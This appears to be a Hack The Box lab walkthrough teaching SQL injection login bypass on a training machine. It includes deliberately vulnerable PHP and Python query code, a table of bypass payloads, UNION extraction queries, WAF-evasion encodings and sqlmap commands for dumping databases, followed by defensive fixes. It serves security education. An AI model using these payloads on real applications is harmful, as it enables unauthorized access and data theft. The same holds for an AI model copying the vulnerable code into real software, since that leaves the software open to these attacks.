# Appointment — Hack The Box (Starting Point)

**OS:** Linux  
**Difficulty:** Very Easy  
**IP:** 10.129.X.X  
**Creator:** HTB  
**Release Date:** 2021  

---

## Summary

Appointment is a very easy Linux machine from the HTB Starting Point track that introduces **SQL Injection (SQLi)** — specifically, a login bypass technique against a MySQL-backed web application. The target runs an Apache web server with a login form that directly concatenates user input into an SQL query without sanitization or parameterization. By injecting a MySQL comment character (`#`) into the username field, the password validation is entirely bypassed, granting access to the admin dashboard and the flag.

SQL Injection has been a top web vulnerability since the OWASP Top 10 was first published in 2004. Despite being well-understood and easily preventable with parameterized queries, it remains devastatingly common. Some of the largest data breaches in history — including Sony Pictures (2011, 77 million accounts), Heartland Payment Systems (2008, 134 million credit cards), and TalkTalk (2015, 157,000 customers) — were caused by SQL Injection. This machine teaches the most fundamental SQLi technique: authentication bypass.

**Estimated completion time:** 10–15 minutes

---

## Attack Chain

```
Nmap Scan
 └── Port 80 — HTTP (Apache 2.4.38)
      └── Web application with login form
           └── Gobuster → directory enumeration (finds endpoints)
                └── SQL Injection in username field
                     └── Payload: admin'#
                          └── Password check bypassed → admin dashboard → flag
```

---

## Background — SQL Injection

### What is SQL Injection?

SQL Injection is a code injection technique that exploits vulnerabilities in applications that construct SQL queries using user input. When user-supplied data is inserted directly into an SQL query string without proper sanitization or parameterization, an attacker can modify the query's logic to:

- **Bypass authentication** (login without valid credentials)
- **Extract data** (read entire databases)
- **Modify data** (INSERT, UPDATE, DELETE records)
- **Execute commands** (via xp_cmdshell in MSSQL, or INTO OUTFILE in MySQL)
- **Read/write files** (LOAD_FILE, INTO OUTFILE)

### OWASP Classification

SQL Injection falls under **OWASP A03:2021 — Injection**, which covers:
- SQL Injection
- NoSQL Injection
- OS Command Injection
- LDAP Injection
- XPath Injection
- Expression Language (EL) Injection

In the OWASP 2017 edition, Injection was ranked **#1**. It dropped to **#3** in 2021, but remains one of the most critical and commonly exploited vulnerability classes.

### Types of SQL Injection

| Type | Subtype | Description | Visibility |
|------|---------|-------------|-----------|
| **In-Band** | **Error-Based** | Database error messages reveal query structure and data | Error messages visible |
| **In-Band** | **UNION-Based** | UNION SELECT appends attacker's query results to legitimate output | Data visible in page |
| **Blind** | **Boolean-Based** | True/false responses reveal data one bit at a time | No data visible, different page behavior |
| **Blind** | **Time-Based** | Response time differences reveal data | No data visible, timing differences |
| **Out-of-Band** | **DNS/HTTP** | Data exfiltrated via DNS queries or HTTP requests to attacker's server | No in-app visibility |
| **Second-Order** | **Stored** | Malicious input stored in DB, executed later in a different query | Delayed execution |

### How SQL Injection Works — The Vulnerable Pattern

A vulnerable login form constructs the SQL query by **string concatenation**:

```python
# VULNERABLE CODE (Python example)
username = request.form['username']
password = request.form['password']

query = "SELECT * FROM users WHERE username='" + username + "' AND password='" + password + "'"
cursor.execute(query)
```

In PHP:
```php
// VULNERABLE CODE
$username = $_POST['username'];
$password = $_POST['password'];

$query = "SELECT * FROM users WHERE username='$username' AND password='$password'";
$result = mysqli_query($conn, $query);
```

The user input is placed directly into the SQL string. This allows an attacker to inject SQL syntax that changes the query's behavior.

### How Parameterized Queries Prevent SQLi

```python
# SAFE CODE (Python with parameterized query)
query = "SELECT * FROM users WHERE username=? AND password=?"
cursor.execute(query, (username, password))
```

In PHP with PDO:
```php
// SAFE CODE (PHP with prepared statement)
$stmt = $pdo->prepare("SELECT * FROM users WHERE username=:user AND password=:pass");
$stmt->execute(['user' => $username, 'pass' => $password]);
```

With parameterized queries, user input is treated as **data**, never as **SQL code**. The database engine knows the difference between the query structure and the values, so injection is impossible regardless of what the user types.

---

## Enumeration

### Initial Port Scan

```bash
nmap -sC -sV -Pn 10.129.X.X
```

Expected output:
```
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.38 ((Debian))
|_http-title: Login
|_http-server-header: Apache/2.4.38 (Debian)
```

| Port | Service | Version | Notes |
|------|---------|---------|-------|
| 80 | HTTP | Apache 2.4.38 (Debian) | Login page at root |

Only port 80 is open — this is a purely web-based challenge.

### Web Application Analysis

Navigating to `http://10.129.X.X` shows a simple login form with:
- Username field
- Password field
- Login button

The page title is "Login" and the form submits via POST to the same page.

### Technology Stack Identification

Before attacking, identify the backend technology:

```bash
# Check response headers
curl -I http://10.129.X.X
# Look for: X-Powered-By, Server, Set-Cookie (PHPSESSID = PHP)

# Check for common files
curl -s http://10.129.X.X/robots.txt
curl -s http://10.129.X.X/sitemap.xml
```

The presence of Apache on Debian suggests a **LAMP stack** (Linux + Apache + MySQL + PHP).

### Directory Enumeration with Gobuster

```bash
gobuster dir -u http://10.129.X.X -w /usr/share/wordlists/dirb/common.txt
```

**Gobuster options explained:**

| Flag | Purpose |
|------|---------|
| `dir` | Directory brute-force mode |
| `-u` | Target URL |
| `-w` | Wordlist to use |
| `-t 50` | Number of threads (default 10, increase for speed) |
| `-x php,html,txt` | File extensions to append |
| `-o output.txt` | Save results to file |
| `-k` | Skip TLS certificate verification |
| `-s 200,301,302` | Show only these status codes |
| `-b 404` | Exclude these status codes |

**Common wordlists comparison:**

| Wordlist | Size | Speed | Thoroughness |
|----------|------|-------|-------------|
| `/usr/share/wordlists/dirb/common.txt` | ~4,600 entries | Fast | Basic |
| `/usr/share/wordlists/dirbuster/directory-list-2.3-small.txt` | ~87,000 entries | Medium | Good |
| `/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt` | ~220,000 entries | Slow | Thorough |
| `/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt` | ~30,000 entries | Medium | Good |

**Alternative tools:**

```bash
# ffuf (faster, more flexible)
ffuf -u http://10.129.X.X/FUZZ -w /usr/share/wordlists/dirb/common.txt

# feroxbuster (recursive, Rust-based)
feroxbuster -u http://10.129.X.X -w /usr/share/wordlists/dirb/common.txt

# dirsearch (Python, good for extensions)
dirsearch -u http://10.129.X.X -w /usr/share/wordlists/dirb/common.txt -e php,html
```

The enumeration confirms the login page at the root URL. No other interesting endpoints are found.

---

## Exploitation — SQL Injection (Login Bypass)

### The Injection

Enter the following in the login form:

| Field | Value |
|-------|-------|
| **Username** | `admin'#` |
| **Password** | *(anything, or leave empty)* |

Click "Login" — the dashboard page loads with the flag.

### Why It Works — Step-by-Step Breakdown

**Step 1:** The application constructs the SQL query:
```sql
SELECT * FROM users WHERE username='admin'#' AND password=''
```

**Step 2:** MySQL parses this query. The `#` character is MySQL's single-line comment operator:
```sql
SELECT * FROM users WHERE username='admin'   -- Everything after # is IGNORED
                                             -- #' AND password='' ← this is a comment now
```

**Step 3:** The effective query becomes:
```sql
SELECT * FROM users WHERE username='admin'
```

**Step 4:** This query returns the admin user's row (because a user named "admin" exists). The application sees a valid result and grants access.

### SQL Comment Characters by Database

| Database | Comment Syntax | Example Payload |
|----------|---------------|----------------|
| **MySQL / MariaDB** | `#` | `admin'#` |
| **MySQL / MariaDB** | `-- ` (dash-dash-space) | `admin'-- -` |
| **PostgreSQL** | `--` | `admin'--` |
| **MSSQL** | `--` | `admin'--` |
| **Oracle** | `--` | `admin'--` |
| **SQLite** | `--` | `admin'--` |

**Important:** In MySQL, `--` requires a space after it (`-- `). The common payload `admin'-- -` adds a trailing `-` to ensure the space is not stripped by the application.

### Comprehensive Login Bypass Payloads

| # | Payload (Username) | Password | How it works |
|---|-------------------|----------|-------------|
| 1 | `admin'#` | *(empty)* | Comments out password check (MySQL) |
| 2 | `admin'-- -` | *(empty)* | Comments out password check (all databases) |
| 3 | `admin' OR '1'='1` | `anything` | Always-true OR condition |
| 4 | `admin' OR '1'='1'#` | *(empty)* | OR + comment |
| 5 | `' OR 1=1#` | *(empty)* | Returns ALL rows; first row is usually admin |
| 6 | `' OR 1=1-- -` | *(empty)* | Same for non-MySQL databases |
| 7 | `' OR '1'='1` | `' OR '1'='1` | Both fields bypass |
| 8 | `admin'/*` | `*/OR '1'='1` | Multi-line comment split across fields |
| 9 | `') OR ('1'='1` | *(empty)* | For queries with parentheses |
| 10 | `admin';--` | *(empty)* | Statement termination + comment |

### Testing with Burp Suite

For a more systematic approach, capture the login request in Burp Suite:

```http
POST / HTTP/1.1
Host: 10.129.X.X
Content-Type: application/x-www-form-urlencoded

username=admin&password=test
```

Then use **Burp Intruder** with a SQLi payload list:
1. Set the `username` parameter as the injection point
2. Load a SQLi wordlist (e.g., `/usr/share/seclists/Fuzzing/SQLi/Generic-SQLi.txt`)
3. Start the attack and look for different response lengths (successful bypass shows a longer page)

### Testing with sqlmap

For automated SQL Injection testing:

```bash
# Basic test
sqlmap -u "http://10.129.X.X/" --data="username=admin&password=test" --batch

# Target specific parameter
sqlmap -u "http://10.129.X.X/" --data="username=admin&password=test" -p username --batch

# Enumerate databases
sqlmap -u "http://10.129.X.X/" --data="username=admin&password=test" -p username --dbs --batch

# Dump the database
sqlmap -u "http://10.129.X.X/" --data="username=admin&password=test" -p username -D <database> --dump --batch
```

**sqlmap flags explained:**

| Flag | Purpose |
|------|---------|
| `-u` | Target URL |
| `--data` | POST data |
| `-p` | Parameter to test |
| `--batch` | Use default answers (non-interactive) |
| `--dbs` | Enumerate databases |
| `-D <name>` | Select database |
| `--tables` | List tables |
| `-T <name>` | Select table |
| `--dump` | Dump table contents |
| `--os-shell` | Attempt OS command execution |
| `--level 5 --risk 3` | Maximum testing intensity |

**Note for OSCP:** sqlmap is **restricted** in the OSCP exam — it can only be used against one target, and only after manual SQLi is proven. Always demonstrate manual exploitation first.

### Authentication Bypass vs Data Exfiltration

This machine demonstrates **authentication bypass** — the simplest form of SQLi. More advanced techniques allow **data exfiltration**:

| Technique | Description | Complexity |
|-----------|-------------|-----------|
| **Login Bypass** | Modify WHERE clause to always return true | Beginner |
| **UNION SELECT** | Append additional SELECT to retrieve data from other tables | Intermediate |
| **Error-Based** | Force database errors that reveal data in error messages | Intermediate |
| **Boolean Blind** | Determine data character-by-character via true/false responses | Advanced |
| **Time-Based Blind** | Determine data via response timing (SLEEP/BENCHMARK) | Advanced |
| **Stacked Queries** | Execute multiple statements (INSERT, UPDATE, DROP) | Advanced |
| **Out-of-Band** | Exfiltrate data via DNS or HTTP callbacks | Expert |

### UNION-Based Extraction Example

If we wanted to go beyond login bypass:

```sql
-- Step 1: Determine number of columns
' ORDER BY 1-- -
' ORDER BY 2-- -
' ORDER BY 3-- -    ← Error here means 2 columns

-- Step 2: Find visible columns
' UNION SELECT 1,2-- -

-- Step 3: Extract database info
' UNION SELECT version(),database()-- -
' UNION SELECT table_name,NULL FROM information_schema.tables WHERE table_schema=database()-- -
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'-- -
' UNION SELECT username,password FROM users-- -
```

### WAF Bypass Techniques

Web Application Firewalls (WAFs) may block common SQLi payloads. Bypass techniques include:

| Technique | Example | Bypasses |
|-----------|---------|---------|
| **Case variation** | `AdMiN'#` | Simple keyword filters |
| **URL encoding** | `admin%27%23` | Input validation on raw input |
| **Double URL encoding** | `admin%2527%2523` | Decoded-then-validated inputs |
| **Comment injection** | `admin'/**/OR/**/1=1#` | Space-based filters |
| **Hex encoding** | `admin'\x23` | Character-based filters |
| **Alternative keywords** | `admin' || 1=1#` (use `||` instead of `OR`) | Keyword-based filters |
| **Whitespace alternatives** | `admin'%09OR%091=1#` (tabs instead of spaces) | Space filters |
| **Scientific notation** | `' OR 1e0=1e0#` | Numeric filters |

### Second-Order SQL Injection

Worth mentioning for education: **Second-order SQLi** occurs when malicious input is stored in the database and executed later:

1. User registers with username: `admin'-- -`
2. The registration query safely uses a prepared statement (no immediate injection)
3. Later, another query uses the stored username **without parameterization**: `SELECT * FROM profiles WHERE username='admin'-- -'`
4. The injection fires in a completely different context

This is much harder to find and test for.

---

## After Login

After successful SQL injection bypass, the admin dashboard loads. The flag is displayed on the dashboard page.

```
Flag: <displayed on the page>
```

---

## Flags

| Flag | Location | Method |
|------|----------|--------|
| flag | Admin dashboard page | SQL Injection login bypass with `admin'#` |

---

## Tools Used

| Tool | Purpose | Installation |
|------|---------|-------------|
| nmap | Port scanning and service detection | Pre-installed on Kali |
| gobuster | Web directory brute-force enumeration | `apt install gobuster` |
| ffuf | Web fuzzing (alternative to gobuster) | `apt install ffuf` |
| curl | HTTP requests and header inspection | Pre-installed |
| Burp Suite | Web proxy for request interception and manipulation | Pre-installed on Kali |
| sqlmap | Automated SQL Injection tool | Pre-installed on Kali |
| Browser | Manual form submission and inspection | Any browser |

---

## Real-World SQL Injection Attacks

| Incident | Year | Database | Impact |
|----------|------|----------|--------|
| **Heartland Payment Systems** | 2008 | Unknown | 134 million credit card numbers stolen via SQLi |
| **Sony PlayStation Network** | 2011 | Unknown | 77 million user accounts compromised |
| **Yahoo** | 2012 | MySQL | 450,000 email credentials leaked |
| **TalkTalk** | 2015 | MySQL | 157,000 customer records stolen by a 15-year-old |
| **Equifax** | 2017 | Apache Struts | 147 million records (not classic SQLi, but injection-class) |
| **Fortnite** | 2019 | Unknown | SQLi in older pages could have compromised player accounts |
| **GhostShell** | 2012 | MySQL | 1.6 million records from 100 universities |

**Key statistic:** According to OWASP, Injection vulnerabilities (including SQLi) affect 94% of applications tested.

---

## Defense Recommendations

### Preventing SQL Injection

1. **Use Parameterized Queries (Prepared Statements)** — The #1 defense. Available in every programming language:

   | Language | Framework | Parameterized Query |
   |----------|-----------|-------------------|
   | PHP | PDO | `$stmt = $pdo->prepare("SELECT * FROM users WHERE user=?");` |
   | Python | sqlite3/psycopg2 | `cursor.execute("SELECT * FROM users WHERE user=?", (input,))` |
   | Java | JDBC | `PreparedStatement ps = conn.prepareStatement("SELECT * FROM users WHERE user=?");` |
   | Node.js | mysql2 | `connection.execute("SELECT * FROM users WHERE user=?", [input])` |
   | C# | ADO.NET | `cmd.Parameters.AddWithValue("@user", input);` |

2. **Use an ORM (Object-Relational Mapper)** — ORMs like SQLAlchemy, Django ORM, Hibernate, and Sequelize generate parameterized queries automatically:
   ```python
   # Django ORM — safe by default
   user = User.objects.filter(username=input_username).first()
   ```

3. **Input Validation** — Whitelist allowed characters. For a username, only allow `[a-zA-Z0-9_]`:
   ```python
   import re
   if not re.match(r'^[a-zA-Z0-9_]+$', username):
       raise ValueError("Invalid username")
   ```

4. **Escape Special Characters** — As a secondary defense (never the primary):
   ```php
   $username = mysqli_real_escape_string($conn, $_POST['username']);
   ```
   **Warning:** Escaping alone is NOT sufficient. It can be bypassed in certain contexts.

5. **Least Privilege Database Access** — The database user should have minimum necessary permissions:
   ```sql
   -- Create a limited user
   CREATE USER 'webapp'@'localhost' IDENTIFIED BY 'strong_password';
   GRANT SELECT ON mydb.users TO 'webapp'@'localhost';
   -- Do NOT grant INSERT, UPDATE, DELETE, DROP, FILE, etc.
   ```

6. **Web Application Firewall (WAF)** — Deploy a WAF (ModSecurity, Cloudflare, AWS WAF) as an additional layer:
   - Blocks known SQLi patterns
   - Should NOT be the only defense (can be bypassed)
   - Provides logging and alerting for SQLi attempts

7. **Error Handling** — Never display database errors to users:
   ```php
   // BAD — reveals database structure
   die("Error: " . mysqli_error($conn));
   
   // GOOD — generic error message
   die("Login failed. Please try again.");
   ```

8. **Store Password Hashes, Not Plaintext** — Even if SQLi extracts the user table, hashed passwords (bcrypt, Argon2) cannot be used directly

---

## Key Takeaways

1. **SQL Injection is OWASP A03** — Injection remains one of the most critical web vulnerability categories. Despite being well-understood and easily preventable, it appears in the majority of web application penetration tests. The simplest form — login bypass with `admin'#` or `' OR 1=1-- -` — should be one of the first things tested on any login form

2. **Know Your Comment Characters** — MySQL uses `#` and `-- ` (with space), while PostgreSQL, MSSQL, Oracle, and SQLite use `--`. Always try both comment styles when testing. The payload `admin'-- -` works across most databases

3. **Parameterized Queries Are the Solution** — The definitive fix for SQL Injection is using parameterized queries (prepared statements). This is a simple change that completely eliminates the vulnerability. If you find SQLi in an assessment, the recommendation is always: "Use parameterized queries"

4. **sqlmap for Automation** — sqlmap is the standard tool for automated SQL Injection exploitation. It can detect injection, enumerate databases, dump data, and even get OS shells. However, manual testing first is essential — both for understanding and for OSCP exam requirements

5. **Gobuster/ffuf for Web Enumeration** — Directory brute-forcing is a standard first step for web applications. It reveals hidden pages, admin panels, API endpoints, and backup files. Use multiple wordlists and file extensions (`.php`, `.html`, `.bak`, `.old`)

6. **Defense in Depth** — No single defense is sufficient. Combine parameterized queries + input validation + least privilege + WAF + error handling. Each layer catches different attack variations

7. **OSCP Relevance** — SQL Injection is a core OSCP topic. Manual SQLi (especially login bypass and UNION-based extraction) is essential knowledge. Remember that sqlmap is restricted in the OSCP exam — prove manual exploitation first, then use sqlmap if needed on the allowed target

---

## References

- OWASP SQL Injection: https://owasp.org/www-community/attacks/SQL_Injection
- OWASP Testing Guide — SQLi: https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection
- PortSwigger Web Security Academy — SQLi: https://portswigger.net/web-security/sql-injection
- sqlmap Documentation: https://sqlmap.org/
- PayloadsAllTheThings — SQL Injection: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection
- HackTricks — SQL Injection: https://book.hacktricks.xyz/pentesting-web/sql-injection
- CWE-89 — SQL Injection: https://cwe.mitre.org/data/definitions/89.html
- MySQL Comment Syntax: https://dev.mysql.com/doc/refman/8.0/en/comments.html
